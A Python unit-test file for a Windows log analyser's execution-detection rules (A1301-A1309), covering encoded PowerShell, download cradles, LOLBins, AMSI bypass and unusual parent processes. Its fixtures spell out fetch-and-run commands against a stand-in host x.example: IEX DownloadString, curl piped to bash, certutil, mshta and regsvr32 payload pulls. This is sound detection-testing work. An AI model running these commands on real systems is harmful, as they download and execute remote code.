"""Execution rules (A1301-A1309)."""

import base64
import unittest

from builders import analyze, event, fired, only

POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
ENCODED = base64.b64encode("Write-Host hello".encode("utf-16-le")).decode()


def process(image, line, parent=r"C:\Windows\explorer.exe", user="LAB\\alice", offset=0, **extra):
    fields = {"Image": image, "CommandLine": line, "ParentImage": parent, "User": user, "IntegrityLevel": "Medium"}
    fields.update(extra)
    return event(1, "sysmon", offset=offset, **fields)


def command(program, line, offset=0, **extra):
    return event(
        4688,
        offset=offset,
        NewProcessName=program,
        CommandLine=line,
        SubjectUserName="alice",
        SubjectDomainName="LAB",
        TargetUserName="alice",
        ParentProcessName=r"C:\Windows\explorer.exe",
        **extra,
    )


def script(text, offset=0, number=1, total=1, block="{2222}", path=""):
    return event(
        4104,
        "powershell",
        offset=offset,
        ScriptBlockId=block,
        ScriptBlockText=text,
        MessageNumber=str(number),
        MessageTotal=str(total),
        Path=path,
    )


class EncodedAndDownloadedPowershell(unittest.TestCase):
    def test_encoded_command(self):
        alert = only([command(POWERSHELL, f"powershell.exe -enc {ENCODED}")])
        self.assertEqual((alert.rule, alert.severity), ("A1301", "medium"))
        self.assertTrue(any("decoded: write-host hello" in line for line in alert.evidence), alert.evidence)

    def test_hidden_and_bypassing_flags_raise_it(self):
        alert = only([command(POWERSHELL, f"powershell.exe -w hidden -ep bypass -enc {ENCODED}")])
        self.assertEqual(alert.severity, "high")

    def test_short_form_through_another_program(self):
        self.assertIn(
            "A1301",
            fired(
                [command(r"C:\Windows\System32\wbem\WMIC.exe", f'wmic process call create "powershell -e {ENCODED}"')]
            ),
        )

    def test_ordinary_powershell(self):
        self.assertEqual(fired([command(POWERSHELL, "powershell.exe -File C:\\Scripts\\backup.ps1 -Verbose")]), set())

    def test_download_cradle(self):
        alert = only(
            [
                process(
                    POWERSHELL,
                    "powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://x.example/a.ps1')\"",
                )
            ]
        )
        self.assertEqual((alert.rule, alert.severity), ("A1302", "high"))

    def test_cradle_in_a_script_block(self):
        self.assertIn("A1302", fired([script("iwr https://x.example/a.ps1 -UseBasicParsing | iex")]))

    def test_piping_curl_into_a_shell(self):
        self.assertIn("A1302", fired([command(CMD, "curl https://x.example/a.sh | bash")]))

    def test_a_download_without_execution_is_a_plain_download(self):
        self.assertEqual(
            only([command(POWERSHELL, "Invoke-WebRequest https://x.example/a.zip -OutFile C:\\temp\\a.zip")]).rule,
            "A1304",
        )


class ScriptBlocks(unittest.TestCase):
    def test_assembly_loaded_from_memory(self):
        self.assertEqual(only([script("[Reflection.Assembly]::Load([byte[]](1,2,3))")]).rule, "A1303")

    def test_amsi_bypass(self):
        self.assertEqual(
            only([script("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')")]).rule, "A1303"
        )

    def test_strings_built_from_fragments(self):
        alerts = analyze([script("$x = " + "+".join(f"('{chr(97 + i % 26)}'+'{i}')" for i in range(20)))])
        self.assertEqual([a.rule for a in alerts], ["A1303"])
        self.assertIn("quoted fragments", alerts[0].summary)

    def test_an_ordinary_script_is_quiet(self):
        self.assertEqual(
            fired([script("$s = Get-Service; $s | Where-Object Status -eq 'Running' | Select-Object -First 5")]), set()
        )


class ToolsAndPaths(unittest.TestCase):
    def test_certutil_and_bitsadmin(self):
        self.assertEqual(
            only(
                [command(r"C:\Windows\System32\certutil.exe", "certutil -urlcache -f http://x.example/a.exe a.exe")]
            ).severity,
            "medium",
        )
        self.assertIn(
            "A1304",
            fired(
                [
                    command(
                        r"C:\Windows\System32\bitsadmin.exe",
                        "/transfer j /download /priority high http://x.example/a.exe C:\\temp\\a.exe",
                    )
                ]
            ),
        )

    def test_curl_is_low(self):
        self.assertEqual(
            only([command(r"C:\Windows\System32\curl.exe", "curl -o a.zip https://x.example/a.zip")]).severity, "low"
        )

    def test_lolbins(self):
        self.assertEqual(
            only([process(r"C:\Windows\System32\mshta.exe", "mshta https://x.example/a.hta")]).rule, "A1305"
        )
        self.assertEqual(
            only(
                [
                    process(
                        r"C:\Windows\System32\rundll32.exe",
                        "rundll32.exe javascript:" + chr(34) + "\\..\\mshtml,RunHTMLApplication " + chr(34) + ";x",
                    )
                ]
            ).rule,
            "A1305",
        )
        self.assertEqual(
            only(
                [process(r"C:\Windows\System32\regsvr32.exe", "regsvr32 /s /u /i:https://x.example/s.sct scrobj.dll")]
            ).rule,
            "A1305",
        )

    def test_system_binaries_used_normally(self):
        for image, line in (
            (r"C:\Windows\System32\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"),
            (r"C:\Windows\System32\msiexec.exe", "msiexec.exe /i C:\\temp\\app.msi /qn"),
            (r"C:\Windows\System32\wbem\WMIC.exe", "wmic logicaldisk get name"),
        ):
            self.assertNotIn("A1305", fired([process(image, line)]), line)

    def test_execution_from_a_writable_directory(self):
        for image in (
            r"C:\Users\Public\tools\a.exe",
            r"C:\ProgramData\vendor\x.exe",
            r"C:\Windows\Temp\stage\run.exe",
            r"C:\Users\alice\Downloads\tool.exe",
        ):
            alert = only([process(image, f'"{image}"')])
            self.assertEqual((alert.rule, alert.severity), ("A1306", "medium"), image)

    def test_vendor_folders_under_appdata_are_allowed(self):
        for image in (
            r"C:\Users\alice\AppData\Local\Programs\Python\Python312\python.exe",
            r"C:\Program Files\App\app.exe",
            r"C:\Users\alice\AppData\Local\Microsoft\Teams\Teams.exe",
        ):
            self.assertNotIn("A1306", fired([process(image, f'"{image}"')]), image)

    def test_running_as_system_from_a_writable_directory_is_high(self):
        alert = only(
            [process(r"C:\ProgramData\vendor\x.exe", "x.exe", user="NT AUTHORITY\\SYSTEM", IntegrityLevel="System")]
        )
        self.assertEqual(alert.severity, "high")


class UnlikelyParents(unittest.TestCase):
    def test_shell_from_a_document_reader(self):
        alert = only([process(CMD, "cmd /c x", parent=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE")])
        self.assertEqual((alert.rule, alert.severity), ("A1307", "high"))

    def test_discovery_command_from_an_accessibility_tool(self):
        alert = only(
            [
                process(
                    r"C:\Windows\System32\whoami.exe",
                    "whoami",
                    parent=r"C:\Windows\System32\osk.exe",
                    user="NT AUTHORITY\\SYSTEM",
                )
            ]
        )
        self.assertEqual(alert.rule, "A1307")

    def test_shell_from_a_core_process(self):
        self.assertEqual(
            only([process(CMD, "cmd /c x", parent=r"C:\Windows\System32\services.exe")]).severity, "medium"
        )
        self.assertEqual(only([process(CMD, "cmd /c x", parent=r"C:\Windows\System32\lsass.exe")]).severity, "critical")
        self.assertEqual(only([process(CMD, "cmd /c x", parent=r"C:\Windows\System32\ftp.exe")]).severity, "high")
        self.assertEqual(only([process(CMD, "cmd /c x", parent=r"C:\Windows\System32\svchost.exe")]).severity, "info")

    def test_a_normal_parent_is_quiet(self):
        self.assertEqual(fired([process(CMD, "cmd /c dir", parent=r"C:\Windows\explorer.exe")]), set())

    def test_program_running_under_another_name(self):
        alert = only([process(r"C:\Windows\System32\svchost.exe", "svchost.exe", OriginalFileName="CALC.EXE")])
        self.assertEqual((alert.rule, alert.severity), ("A1309", "medium"))
        self.assertEqual(
            fired([process(r"C:\Windows\System32\svchost.exe", "svchost.exe", OriginalFileName="svchost.exe")]), set()
        )
        self.assertEqual(fired([process(r"C:\Temp\x.exe", "x.exe", OriginalFileName="?")]), set())


if __name__ == "__main__":
    unittest.main()
